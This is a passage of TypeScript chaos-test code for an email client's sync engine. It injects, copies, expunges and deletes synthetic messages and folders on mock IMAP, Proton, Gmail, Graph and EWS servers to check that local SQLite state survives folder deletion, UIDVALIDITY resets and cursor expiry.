    await safeAttack("wave26-multifolder-copy", mb.accountId, `${mb.providerKind}-phase1-deliver`, async () => {
      await runImapScript(host, port, mb.email, mb.secret, [`CREATE "${target.folderPath}"`]);

      const singleSubject = `Wave26 Single Copy ${tag} ${mb.providerKind}`;
      const singleMsgId = `<wave26-single-${mb.accountId}-${tag}@copy.test>`;
      const singleRaw = buildMimeMessage({
        from: `Wave26 Sender <wave26-single@copy.test>`,
        to: [mb.email],
        subject: singleSubject,
        date: new Date(now - 120_000),
        messageId: singleMsgId,
        textBody: `Wave26 single-message email initially delivered to INBOX before copy to ${target.folderPath}.`,
      });

      const threadRootSubject = `Wave26 Thread Copy ${tag} ${mb.providerKind}`;
      const threadRootMsgId = `<wave26-root-${mb.accountId}-${tag}@copy.test>`;
      const threadRootRaw = buildMimeMessage({
        from: `Wave26 Root <wave26-root@copy.test>`,
        to: [mb.email],
        subject: threadRootSubject,
        date: new Date(now - 90_000),
        messageId: threadRootMsgId,
        textBody: `Wave26 thread root email initially delivered to INBOX before copy to ${target.folderPath}.`,
      });

      const threadReplySubject = `Re: ${threadRootSubject}`;
      const threadReplyMsgId = `<wave26-reply-${mb.accountId}-${tag}@copy.test>`;
      const threadReplyRaw = buildMimeMessage({
        from: `Wave26 Reply <wave26-reply@copy.test>`,
        to: [mb.email],
        subject: threadReplySubject,
        date: new Date(now - 30_000),
        messageId: threadReplyMsgId,
        inReplyTo: threadRootMsgId,
        references: [threadRootMsgId],
        textBody: `Wave26 thread reply in INBOX referencing root ${threadRootMsgId}.`,
      });

      for (const raw of [singleRaw, threadRootRaw, threadReplyRaw]) {
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }

      staged.push({
        mb,
        folderPath: target.folderPath,
        singleSubject,
        singleMsgId,
        singleRaw,
        threadRootSubject,
        threadRootMsgId,
        threadRootRaw,
        threadReplySubject,
      });
      return `folder=${target.folderPath} delivered=3`;
    });
  }

  // Sync Phase 1 messages + target folders into SQLite before Phase 2 copy
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  // Phase 2: Copy exact same raw MIME bytes (same Message-ID) into Projects/VIP / Labels/Urgent
  for (const item of staged) {
    await safeAttack("wave26-multifolder-copy", item.mb.accountId, `${item.mb.providerKind}-phase2-copy`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.folderPath,
        rawBase64: item.singleRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.folderPath,
        rawBase64: item.threadRootRaw.toString("base64"),
      });

      await adminFault(ep.adminUrl, "/fault/record-multifolder-copy", {
        accountId: item.mb.accountId,
        scenario: "single-copy",
        folderPath: item.folderPath,
        rootSubject: item.singleSubject,
        rootMessageId: item.singleMsgId,
        expectedMessageCount: 1,
      });
      await adminFault(ep.adminUrl, "/fault/record-multifolder-copy", {
        accountId: item.mb.accountId,
        scenario: "thread-root-copy",
        folderPath: item.folderPath,
        rootSubject: item.threadRootSubject,
        rootMessageId: item.threadRootMsgId,
        replySubject: item.threadReplySubject,
        expectedMessageCount: 2,
      });
      return `copied=2 -> ${item.folderPath}`;
    });
  }
}

/**
 * Wave 27: Multi-Folder IMAP COPY / Proton Labels/* Asymmetric Expunge Lifecycle.
 *
 * After a message is present in BOTH `INBOX` and a custom folder / Proton `Labels/*` folder
 * (identical RFC 5322 Message-ID, deduplicated on delta sync):
 *   - Scenario A (`original-expunged-copy-survives`): Server expunges the INBOX copy while
 *     the copy in `Projects/Wave27Survive` (IMAP) / `Labels/Wave27Survive` (Proton) remains live
 *     (e.g., archiving a labeled message from Inbox on Proton webmail or another IMAP client).
 *     Must NOT delete the message/thread from SQLite (data loss!), must drop `INBOX`, and must
 *     retain the surviving folder/label in `thread_labels`.
 *   - Scenario B (`copy-expunged-original-survives`): Server expunges the copy in
 *     `Projects/Wave27Unlabel` (IMAP) / `Labels/Wave27Unlabel` (Proton) while the INBOX copy
 *     remains live (e.g., removing a Proton label or deleting a duplicate folder copy).
 *     Must keep the message/thread in `INBOX` AND must drop the removed folder/label from
 *     `thread_labels` (no stuck ghost label!).
 */
async function runWave27MultiFolderCopyLifecycle(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 27: Multi-Folder Copy Asymmetric Expunge Lifecycle ===");
  const ep = manifest.endpoints;
  const now = Date.now();
  const tag = `W27_${now.toString(36)}`;

  const targets: Array<{
    accountId: string;
    surviveFolder: string;
    unlabelFolder: string;
  }> = [
    {
      accountId: "imap-1",
      surviveFolder: "Projects/Wave27Survive",
      unlabelFolder: "Projects/Wave27Unlabel",
    },
    {
      accountId: "proton-1",
      surviveFolder: "Labels/Wave27Survive",
      unlabelFolder: "Labels/Wave27Unlabel",
    },
  ];

  interface StagedLifecycle {
    mb: MailboxSpec;
    host: string;
    port: number;
    surviveFolder: string;
    unlabelFolder: string;
    archiveSubject: string;
    archiveMsgId: string;
    archiveRaw: Buffer;
    unlabelSubject: string;
    unlabelMsgId: string;
    unlabelRaw: Buffer;
  }

  const staged: StagedLifecycle[] = [];

  // Phase 1: Create folders and deliver both emails to INBOX
  for (const target of targets) {
    const mb = manifest.mailboxes.find((m) => m.accountId === target.accountId);
    if (!mb) continue;
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

    await safeAttack("wave27-copy-lifecycle", mb.accountId, `${mb.providerKind}-phase1-deliver`, async () => {
      await runImapScript(host, port, mb.email, mb.secret, [
        `CREATE "${target.surviveFolder}"`,
        `CREATE "${target.unlabelFolder}"`,
      ]);

      const archiveSubject = `Wave27 ArchiveAfterCopy ${tag} ${mb.providerKind}`;
      const archiveMsgId = `<wave27-archive-${mb.accountId}-${tag}@lifecycle.test>`;
      const archiveRaw = buildMimeMessage({
        from: `Wave27 Archive <wave27-archive@lifecycle.test>`,
        to: [mb.email],
        subject: archiveSubject,
        date: new Date(now - 90_000),
        messageId: archiveMsgId,
        textBody: `Wave27 message copied to ${target.surviveFolder} then expunged from INBOX.`,
      });

      const unlabelSubject = `Wave27 UnlabelAfterCopy ${tag} ${mb.providerKind}`;
      const unlabelMsgId = `<wave27-unlabel-${mb.accountId}-${tag}@lifecycle.test>`;
      const unlabelRaw = buildMimeMessage({
        from: `Wave27 Unlabel <wave27-unlabel@lifecycle.test>`,
        to: [mb.email],
        subject: unlabelSubject,
        date: new Date(now - 60_000),
        messageId: unlabelMsgId,
        textBody: `Wave27 message copied to ${target.unlabelFolder} then expunged from ${target.unlabelFolder}.`,
      });

      for (const raw of [archiveRaw, unlabelRaw]) {
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }

      staged.push({
        mb,
        host,
        port,
        surviveFolder: target.surviveFolder,
        unlabelFolder: target.unlabelFolder,
        archiveSubject,
        archiveMsgId,
        archiveRaw,
        unlabelSubject,
        unlabelMsgId,
        unlabelRaw,
      });
      return `folders=2 delivered=2`;
    });
  }

  // Sync Phase 1: store INBOX rows + discover new folders
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2500));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  // Phase 2: Copy exact MIME bytes (identical Message-ID) into surviveFolder & unlabelFolder
  for (const item of staged) {
    await safeAttack("wave27-copy-lifecycle", item.mb.accountId, `${item.mb.providerKind}-phase2-copy`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.surviveFolder,
        rawBase64: item.archiveRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.unlabelFolder,
        rawBase64: item.unlabelRaw.toString("base64"),
      });
      return `copied=2`;
    });
  }

  // Sync Phase 2: deduplicate copies, merge folder labels onto threads, advance folder_sync_state.last_uid
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2500));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  // Phase 3: Asymmetric expunges
  const expungeBySubject = async (
    host: string,
    port: number,
    email: string,
    secret: string,
    folder: string,
    subject: string,
  ): Promise<number> => {
    const searchRes = await runImapScript(host, port, email, secret, [
      `SELECT "${folder}"`,
      `UID SEARCH SUBJECT "${subject}"`,
    ]);
    const searchReply = searchRes[2] ?? "";
    const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
    const uids = match?.[1]
      ? match[1]
          .trim()
          .split(/\s+/)
          .filter((u) => /^\d+$/.test(u))
      : [];
    if (uids.length === 0) {
      throw new Error(`Wave 27 expected UID in "${folder}" for subject "${subject}", got: ${searchReply.trim()}`);
    }
    await runImapScript(host, port, email, secret, [
      `SELECT "${folder}"`,
      `UID STORE ${uids.join(",")} +FLAGS (\\Deleted)`,
      `EXPUNGE`,
    ]);
    return uids.length;
  };

  for (const item of staged) {
    await safeAttack("wave27-copy-lifecycle", item.mb.accountId, `${item.mb.providerKind}-phase3-expunge`, async () => {
      // Scenario A: Expunge INBOX original while surviveFolder copy stays live
      const expungedInbox = await expungeBySubject(
        item.host,
        item.port,
        item.mb.email,
        item.mb.secret,
        "INBOX",
        item.archiveSubject,
      );
      await adminFault(ep.adminUrl, "/fault/record-multifolder-copy-lifecycle", {
        accountId: item.mb.accountId,
        scenario: "original-expunged-copy-survives",
        folderPath: item.surviveFolder,
        subject: item.archiveSubject,
        messageId: item.archiveMsgId,
        expectInInbox: false,
        expectInFolder: true,
      });

      // Scenario B: Expunge unlabelFolder copy while INBOX original stays live
      const expungedCopy = await expungeBySubject(
        item.host,
        item.port,
        item.mb.email,
        item.mb.secret,
        item.unlabelFolder,
        item.unlabelSubject,
      );
      await adminFault(ep.adminUrl, "/fault/record-multifolder-copy-lifecycle", {
        accountId: item.mb.accountId,
        scenario: "copy-expunged-original-survives",
        folderPath: item.unlabelFolder,
        subject: item.unlabelSubject,
        messageId: item.unlabelMsgId,
        expectInInbox: true,
        expectInFolder: false,
      });

      return `expungedInbox=${expungedInbox} expungedCopy=${expungedCopy}`;
    });
  }
}

/**
 * Wave 28: Multi-Folder Copy Survival Across Server-Side Folder Deletion & UIDVALIDITY Reset.
 *
 * Tests `imapSync.ts` deleted-folder pruning and UIDVALIDITY reset paths against deduplicated
 * multi-folder messages (`message_folder_copies`) on IMAP & Proton Bridge:
 *   - Scenario A (`folder-delete-primary-copy-survives`): A brand-new custom folder / Proton
 *     `Labels/*` folder and `INBOX` receive the same RFC 5322 Message-ID before sync. Because
 *     `imapDeltaSync` syncs `newFolders` before `existingFolders`, the primary `messages` row
 *     lands in the custom folder while `INBOX` is recorded in `message_folder_copies`. Then
 *     the server deletes the custom folder while `INBOX` keeps the live message. SuiteMail
 *     must promote the surviving `INBOX` copy instead of permanently deleting the live INBOX email.
 *   - Scenario B (`folder-delete-secondary-copy-orphans`): A message is synced in `INBOX` first
 *     (primary row), then copied to a new custom folder / Proton label (secondary row in
 *     `message_folder_copies`), then the custom folder is deleted on the server. SuiteMail
 *     must preserve `INBOX`, drop the deleted label, and purge the orphaned `message_folder_copies` row.
 *   - Scenario C (`uidvalidity-reset-primary-expunged-copy-survives`): A message has its primary
 *     row in a custom folder and a surviving copy in `INBOX` (`message_folder_copies`). The server
 *     expunges the message from the custom folder AND bumps that folder's `UIDVALIDITY`. SuiteMail
 *     must promote the surviving `INBOX` copy before purging the invalidated folder's rows.
 */
async function runWave28MultiFolderDeleteAndUidValidityReset(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 28: Multi-Folder Delete & UIDVALIDITY Reset Survival ===");
  const ep = manifest.endpoints;
  const now = Date.now();
  const tag = `W28_${now.toString(36)}`;

  const targets: Array<{
    accountId: string;
    doomedPrimaryFolder: string;
    doomedSecondaryFolder: string;
    uidResetFolder: string;
  }> = [
    {
      accountId: "imap-1",
      doomedPrimaryFolder: "Projects/Wave28DoomedPrimary",
      doomedSecondaryFolder: "Projects/Wave28DoomedSecondary",
      uidResetFolder: "Projects/Wave28UidReset",
    },
    {
      accountId: "proton-1",
      doomedPrimaryFolder: "Labels/Wave28DoomedPrimary",
      doomedSecondaryFolder: "Labels/Wave28DoomedSecondary",
      uidResetFolder: "Labels/Wave28UidReset",
    },
  ];

  interface StagedW28 {
    mb: MailboxSpec;
    host: string;
    port: number;
    doomedPrimaryFolder: string;
    doomedSecondaryFolder: string;
    uidResetFolder: string;
    primarySubject: string;
    primaryMsgId: string;
    primaryRaw: Buffer;
    secondarySubject: string;
    secondaryMsgId: string;
    secondaryRaw: Buffer;
    uidResetSubject: string;
    uidResetMsgId: string;
    uidResetRaw: Buffer;
  }

  const staged: StagedW28[] = [];

  // Phase 1: Create all 3 folders and deliver each message to its PRIMARY folder only:
  //   - Scenario A (M_A) -> doomedPrimaryFolder (primary row lands in doomedPrimaryFolder)
  //   - Scenario B (M_B) -> INBOX (primary row lands in INBOX)
  //   - Scenario C (M_C) -> uidResetFolder (primary row lands in uidResetFolder)
  for (const target of targets) {
    const mb = manifest.mailboxes.find((m) => m.accountId === target.accountId);
    if (!mb) continue;
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

    await safeAttack("wave28-folder-lifecycle", mb.accountId, `${mb.providerKind}-phase1-deliver-primaries`, async () => {
      await runImapScript(host, port, mb.email, mb.secret, [
        `CREATE "${target.doomedPrimaryFolder}"`,
        `CREATE "${target.doomedSecondaryFolder}"`,
        `CREATE "${target.uidResetFolder}"`,
      ]);

      const primarySubject = `Wave28 PrimaryDeleted ${tag} ${mb.providerKind}`;
      const primaryMsgId = `<wave28-primary-${mb.accountId}-${tag}@lifecycle.test>`;
      const primaryRaw = buildMimeMessage({
        from: `Wave28 Primary <wave28-primary@lifecycle.test>`,
        to: [mb.email],
        subject: primarySubject,
        date: new Date(now - 95_000),
        messageId: primaryMsgId,
        textBody: `Wave28 message with primary row in ${target.doomedPrimaryFolder} and surviving copy in INBOX.`,
      });

      const secondarySubject = `Wave28 SecondaryDeleted ${tag} ${mb.providerKind}`;
      const secondaryMsgId = `<wave28-secondary-${mb.accountId}-${tag}@lifecycle.test>`;
      const secondaryRaw = buildMimeMessage({
        from: `Wave28 Secondary <wave28-secondary@lifecycle.test>`,
        to: [mb.email],
        subject: secondarySubject,
        date: new Date(now - 85_000),
        messageId: secondaryMsgId,
        textBody: `Wave28 message with primary row in INBOX and secondary copy in ${target.doomedSecondaryFolder}.`,
      });

      const uidResetSubject = `Wave28 UidReset ${tag} ${mb.providerKind}`;
      const uidResetMsgId = `<wave28-uidreset-${mb.accountId}-${tag}@lifecycle.test>`;
      const uidResetRaw = buildMimeMessage({
        from: `Wave28 UidReset <wave28-uidreset@lifecycle.test>`,
        to: [mb.email],
        subject: uidResetSubject,
        date: new Date(now - 75_000),
        messageId: uidResetMsgId,
        textBody: `Wave28 message with primary row in ${target.uidResetFolder} (expunged+UIDVALIDITY bump) and surviving copy in INBOX.`,
      });

      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: target.doomedPrimaryFolder,
        rawBase64: primaryRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: secondaryRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: target.uidResetFolder,
        rawBase64: uidResetRaw.toString("base64"),
      });

      staged.push({
        mb,
        host,
        port,
        doomedPrimaryFolder: target.doomedPrimaryFolder,
        doomedSecondaryFolder: target.doomedSecondaryFolder,
        uidResetFolder: target.uidResetFolder,
        primarySubject,
        primaryMsgId,
        primaryRaw,
        secondarySubject,
        secondaryMsgId,
        secondaryRaw,
        uidResetSubject,
        uidResetMsgId,
        uidResetRaw,
      });
      return `folders=3 primaries=3`;
    });
  }

  // Sync Phase 1: store primary rows in doomedPrimaryFolder (A), INBOX (B), and uidResetFolder (C)
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 2: Deliver the SECONDARY copies (identical RFC 5322 Message-IDs):
  //   - Scenario A (M_A) -> INBOX (secondary copy in message_folder_copies)
  //   - Scenario B (M_B) -> doomedSecondaryFolder (secondary copy in message_folder_copies)
  //   - Scenario C (M_C) -> INBOX (secondary copy in message_folder_copies)
  for (const item of staged) {
    await safeAttack("wave28-folder-lifecycle", item.mb.accountId, `${item.mb.providerKind}-phase2-deliver-copies`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "INBOX",
        rawBase64: item.primaryRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: item.doomedSecondaryFolder,
        rawBase64: item.secondaryRaw.toString("base64"),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: item.mb.providerKind,
        email: item.mb.email,
        mailbox: "INBOX",
        rawBase64: item.uidResetRaw.toString("base64"),
      });

      return `copies=3`;
    });
  }

  // Sync Phase 2: populate messages + message_folder_copies + folder_sync_state
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  // Phase 3: Delete doomedPrimaryFolder & doomedSecondaryFolder; expunge + bump UIDVALIDITY on uidResetFolder.
  for (const item of staged) {
    await safeAttack("wave28-folder-lifecycle", item.mb.accountId, `${item.mb.providerKind}-phase3-delete-and-reset`, async () => {
      // Scenarios A & B: delete both folders on server while INBOX copies remain live
      await runImapScript(item.host, item.port, item.mb.email, item.mb.secret, [
        `DELETE "${item.doomedPrimaryFolder}"`,
        `DELETE "${item.doomedSecondaryFolder}"`,
      ]);

      // Scenario C: expunge message from uidResetFolder AND bump UIDVALIDITY on uidResetFolder
      const searchRes = await runImapScript(item.host, item.port, item.mb.email, item.mb.secret, [
        `SELECT "${item.uidResetFolder}"`,
        `UID SEARCH SUBJECT "${item.uidResetSubject}"`,
      ]);
      const searchReply = searchRes[2] ?? "";
      const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
      const uids = match?.[1]
        ? match[1]
            .trim()
            .split(/\s+/)
            .filter((u) => /^\d+$/.test(u))
        : [];
      if (uids.length === 0) {
        throw new Error(`Wave 28 expected UID in "${item.uidResetFolder}" for "${item.uidResetSubject}", got: ${searchReply.trim()}`);
      }
      await runImapScript(item.host, item.port, item.mb.email, item.mb.secret, [
        `SELECT "${item.uidResetFolder}"`,
        `UID STORE ${uids.join(",")} +FLAGS (\\Deleted)`,
        `EXPUNGE`,
      ]);
      const bumpEndpoint =
        item.mb.providerKind === "imap" ? "/fault/imap/bump-uidvalidity" : "/fault/proton/bump-uidvalidity";
      await adminFault(ep.adminUrl, bumpEndpoint, {
        email: item.mb.email,
        mailbox: item.uidResetFolder,
      });

      await adminFault(ep.adminUrl, "/fault/record-multifolder-folder-lifecycle", {
        accountId: item.mb.accountId,
        scenario: "folder-delete-primary-copy-survives",
        folderPath: item.doomedPrimaryFolder,
        subject: item.primarySubject,
        messageId: item.primaryMsgId,
        expectFolderDeleted: true,
      });
      await adminFault(ep.adminUrl, "/fault/record-multifolder-folder-lifecycle", {
        accountId: item.mb.accountId,
        scenario: "folder-delete-secondary-copy-orphans",
        folderPath: item.doomedSecondaryFolder,
        subject: item.secondarySubject,
        messageId: item.secondaryMsgId,
        expectFolderDeleted: true,
      });
      await adminFault(ep.adminUrl, "/fault/record-multifolder-folder-lifecycle", {
        accountId: item.mb.accountId,
        scenario: "uidvalidity-reset-primary-expunged-copy-survives",
        folderPath: item.uidResetFolder,
        subject: item.uidResetSubject,
        messageId: item.uidResetMsgId,
        expectFolderDeleted: false,
      });

      return `deleted=2 uidResetExpunged=${uids.length}`;
    });
  }
}

/**
 * Wave 29: Historical Out-of-Window Mail Preservation Across Cursor-Reset Stale Pruning
 * (Gmail, Microsoft Graph, Exchange EWS).
 *
 * Targets the seconds-vs-milliseconds cutoff unit mismatch in:
 * - src/services/gmail/sync.ts (initialSync pruneMissing: afterSec vs threads.last_message_at in ms)
 * - src/services/microsoft/graphSync.ts (pruneStaleMessagesAfterFullSync: cutoffSec vs messages.date in ms)
 *   which is shared by both Microsoft Graph (410 deltaLink reset) and Exchange EWS (ErrorInvalidSyncStateData reset).
 *
 * Phase 1: Deliver a 400-day-old historical email (outside the default 365-day full-resync window)
 *          and a recent control email (age 0d) to Gmail, Graph, and EWS. On EWS, emit an UpdateItem
 *          ReadFlagChange on the 400d email so incremental SyncFolderItems ingests it into local SQLite.
 *          Trigger sync and verify both emails are cached in local SQLite.
 * Phase 2: Permanently delete the recent control email on the server (leaving the 400d historical email
 *          LIVE on the server), then expire each provider's sync cursor (Gmail 404, Graph 410, EWS
 *          ErrorInvalidSyncStateData) and trigger sync.
 *
 * Expected invariant:
 * - The deleted in-window control email MUST be pruned by cursor-reset stale pruning.
 * - The still-live 400-day-old historical email (outside the 365d resync window, already cached locally)
 *   MUST NOT be wiped out by the cursor-reset stale pruner.
 */
async function runWave29HistoricalCursorResetPreservation(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const historicalAgeDays = 400;

  type StagedItem = {
    mb: MailboxSpec;
    historicalSubject: string;
    historicalId: string;
    controlSubject: string;
    controlId: string;
    ingestedBeforeReset: boolean;
  };
  const staged: StagedItem[] = [];

  // Phase 1: Deliver 400-day-old historical email + recent control email on Gmail, Graph, and EWS
  for (const mb of manifest.mailboxes) {
    if (mb.providerKind !== "gmail" && mb.providerKind !== "msgraph" && mb.providerKind !== "ews") continue;

    await safeAttack("wave29-historical-cursor-reset", mb.accountId, `${mb.providerKind}-phase1-deliver`, async () => {
      const historicalSubject = `Wave29-Historical-400d-${mb.accountId}-${tag}`;
      const controlSubject = `Wave29-Control-Recent-${mb.accountId}-${tag}`;

      const histRes = await adminFaultJson<{ ok: boolean; id: string; dateMs: number }>(
        ep.adminUrl,
        "/fault/deliver-historical",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          subject: historicalSubject,
          textBody: `Wave 29 historical 400-day-old email for ${mb.accountId}`,
          from: "archive@historical.test",
          ageDays: historicalAgeDays,
        },
      );
      const ctrlRes = await adminFaultJson<{ ok: boolean; id: string; dateMs: number }>(
        ep.adminUrl,
        "/fault/deliver-historical",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          subject: controlSubject,
          textBody: `Wave 29 recent control email for ${mb.accountId}`,
          from: "control@recent.test",
          ageDays: 0,
        },
      );

      // On EWS, SyncFolderItems skips Create events older than after_ms (365d),
      // but ingests ReadFlagChange / Update events for older items. Emit a ReadFlagChange
      // so the 400-day-old item is genuinely cached in local SQLite before the cursor reset.
      if (mb.providerKind === "ews" && histRes.id) {
        const soapBody = `<m:UpdateItem ConflictResolution="AlwaysOverwrite"><m:ItemChanges><t:ItemChange><t:ItemId Id="${histRes.id}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>true</t:IsRead></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`;
        const updRes = await fetch(ep.ewsUrl, {
          method: "POST",
          headers: {
            Authorization: `Bearer ${mb.secret}`,
            "Content-Type": "text/xml; charset=utf-8",
            "X-AnchorMailbox": mb.email,
          },
          body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages"><soap:Body>${soapBody}</soap:Body></soap:Envelope>`,
        });
        if (!updRes.ok) {
          throw new Error(`EWS UpdateItem failed for historical item ${histRes.id}: HTTP ${updRes.status}`);
        }
      }

      staged.push({
        mb,
        historicalSubject,
        historicalId: histRes.id,
        controlSubject,
        controlId: ctrlRes.id,
        ingestedBeforeReset: false,
      });
      return `histId=${histRes.id} ctrlId=${ctrlRes.id}`;
    });
  }

  // Sync Phase 1: Wait until all historical & control emails are ingested into local SQLite
  for (let attempt = 0; attempt < 3; attempt++) {
    await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
    await new Promise((r) => setTimeout(r, 3500));
    let allCached = true;
    for (const item of staged) {
      if (item.ingestedBeforeReset) continue;
      const histCheck = await adminFaultJson<{ cached: boolean; date: number | null }>(
        ep.adminUrl,
        "/fault/check-subject-cached",
        { accountId: item.mb.accountId, subject: item.historicalSubject },
      );
      const ctrlCheck = await adminFaultJson<{ cached: boolean; date: number | null }>(
        ep.adminUrl,
        "/fault/check-subject-cached",
        { accountId: item.mb.accountId, subject: item.controlSubject },
      );
      if (histCheck.cached && ctrlCheck.cached) {
        item.ingestedBeforeReset = true;
      } else {
        allCached = false;
      }
    }
    if (allCached) break;
  }

  // Phase 2: Permanently delete the recent control email, leave the 400d historical email LIVE,
  // and expire each provider's sync cursor to trigger full-resync + stale pruning.
  for (const item of staged) {
    await safeAttack("wave29-historical-cursor-reset", item.mb.accountId, `${item.mb.providerKind}-phase2-expire-cursor`, async () => {
      if (item.mb.providerKind === "gmail") {
        const delRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${item.controlId}`, {
          method: "DELETE",
          headers: { Authorization: `Bearer ${item.mb.secret}` },
        });
        if (!delRes.ok) throw new Error(`Gmail DELETE control message failed: HTTP ${delRes.status}`);
        await adminFault(ep.adminUrl, "/fault/gmail/expire-history", { email: item.mb.email });
      } else if (item.mb.providerKind === "msgraph") {
        const delRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${item.controlId}`, {
          method: "DELETE",
          headers: { Authorization: `Bearer ${item.mb.secret}` },
        });
        if (!delRes.ok) throw new Error(`Graph DELETE control message failed: HTTP ${delRes.status}`);
        await adminFault(ep.adminUrl, "/fault/graph/expire-delta", { email: item.mb.email });
      } else if (item.mb.providerKind === "ews") {
        const soapBody = `<m:DeleteItem DeleteType="HardDelete"><m:ItemIds><t:ItemId Id="${item.controlId}"/></m:ItemIds></m:DeleteItem>`;
        const delRes = await fetch(ep.ewsUrl, {
          method: "POST",
          headers: {
            Authorization: `Bearer ${item.mb.secret}`,
            "Content-Type": "text/xml; charset=utf-8",
            "X-AnchorMailbox": item.mb.email,
          },
          body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages"><soap:Body>${soapBody}</soap:Body></soap:Envelope>`,
        });
        if (!delRes.ok) throw new Error(`EWS HardDelete control message failed: HTTP ${delRes.status}`);
        await adminFault(ep.adminUrl, "/fault/ews/expire-syncstate", { email: item.mb.email, folder: "inbox" });
      }

      await adminFault(ep.adminUrl, "/fault/record-historical-cursor-reset", {
        accountId: item.mb.accountId,
        historicalSubject: item.historicalSubject,
        controlDeletedSubject: item.controlSubject,
        ingestedBeforeReset: item.ingestedBeforeReset,
        historicalAgeDays,
      });

      return `ingestedBeforeReset=${item.ingestedBeforeReset} controlDeleted=${item.controlId}`;
    });
  }

  // Trigger recovery sync after cursor invalidation
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 4000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 3000));
}

/**
 * Wave 30: Late-Root Thread Reparenting Label Preservation (IMAP & Proton Bridge).
 *
 * Targets a state-loss bug in `src/services/imap/imapSync.ts`:
 * - Lines 1499-1529 (`reparentOps`): When a late-arriving root message merges an existing child
 *   thread (`oldTid`) into a new unified root thread (`newTid`), `reparentOps` creates `newTid`,
 *   updates `messages.thread_id` and `message_folder_copies.thread_id`, and deletes `oldTid`
 *   from `threads` WITHOUT migrating `thread_labels` from `oldTid` to `newTid` (so ON DELETE
 *   CASCADE wipes `oldTid`'s `thread_labels`).
 * - Lines 483-504 (`storeThreadsAndMessages`): Rebuilds `newTid`'s labels starting from
 *   `getThreadLabelIds(accountId, newTid)` (empty!) and only rescues `"INBOX"` from
 *   `existingOtherMsgs`, silently dropping:
 *     A) Primary custom-folder labels of reparented child messages (`primary-custom-folder-reparent`),
 *     B) Secondary copy / Proton label `thread_labels` backed by `message_folder_copies`
 *        (`secondary-copy-label-reparent`).
 */
async function runWave30LateRootReparentLabelPreservation(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 30: Late-Root Reparenting Label Preservation ===");
  const ep = manifest.endpoints;
  const now = Date.now();
  const tag = `W30_${now.toString(36)}`;

  const targets: Array<{
    accountId: string;
    primaryFolder: string;
    copyFolder: string;
  }> = [
    {
      accountId: "imap-1",
